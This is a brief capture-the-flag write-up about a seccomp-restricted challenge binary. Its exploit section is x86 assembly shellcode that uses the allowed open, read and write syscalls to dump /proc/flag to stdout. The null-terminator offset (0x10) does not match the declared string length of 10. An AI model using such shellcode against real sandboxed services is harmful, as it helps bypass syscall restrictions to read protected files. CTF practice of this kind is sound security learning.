## Description
Opening in ghidra, we can see the program uses libseccomp to filter syscalls. It explicitly allows some syscalls, including open, read, write, and exit. 

So our shellcode can read /proc/flag by calling open to get the FD, then calling read to read the contents into a stack buffer, and finally call write to write the buffer contents to stdout. 
 
## Exploit

```
#include <sys/syscall.h>

.intel_syntax noprefix

#define STRING  "/proc/flag"
#define STRLEN  10

.globl main
.type  main, @function

main:
  call readflag
  .string STRING

readflag: 
  mov eax,[esp]  /* get the return address (ptr to string start)*/
  add eax,0x10  /* get ptr to string end*/
  xor ebx, ebx  
  mov [eax],ebx /* null terminate the string*/

  mov eax,0x5 /* syscall 5 (open)*/
  mov ebx,[esp] /* "/proc/flag"*/
  xor ecx,ecx /* flags = 0 (O_RDONLY)*/
  xor edx,edx 
  int 0x80

  mov ebx,eax /* store the syscall value in ebx for argument 1 */
  mov eax,0x3 /* read(flag file, char* buf ?, size_t count ?)*/
  sub esp,0x800 /* clear bytes on the stack*/
  mov ecx,esp
  mov edx,0x800 /* set count */
  int 0x80
 

  mov eax,0x4   /* write(fd, char* buf, size_t count)*/
  mov ebx,0x1   /* stdout*/
  mov ecx,esp   /* redundant but just in case */
  mov edx,0x800 /* */
  int 0x80

  mov eax,0x1  /* exit*/
  xor ebx,ebx
  int 0x80
```
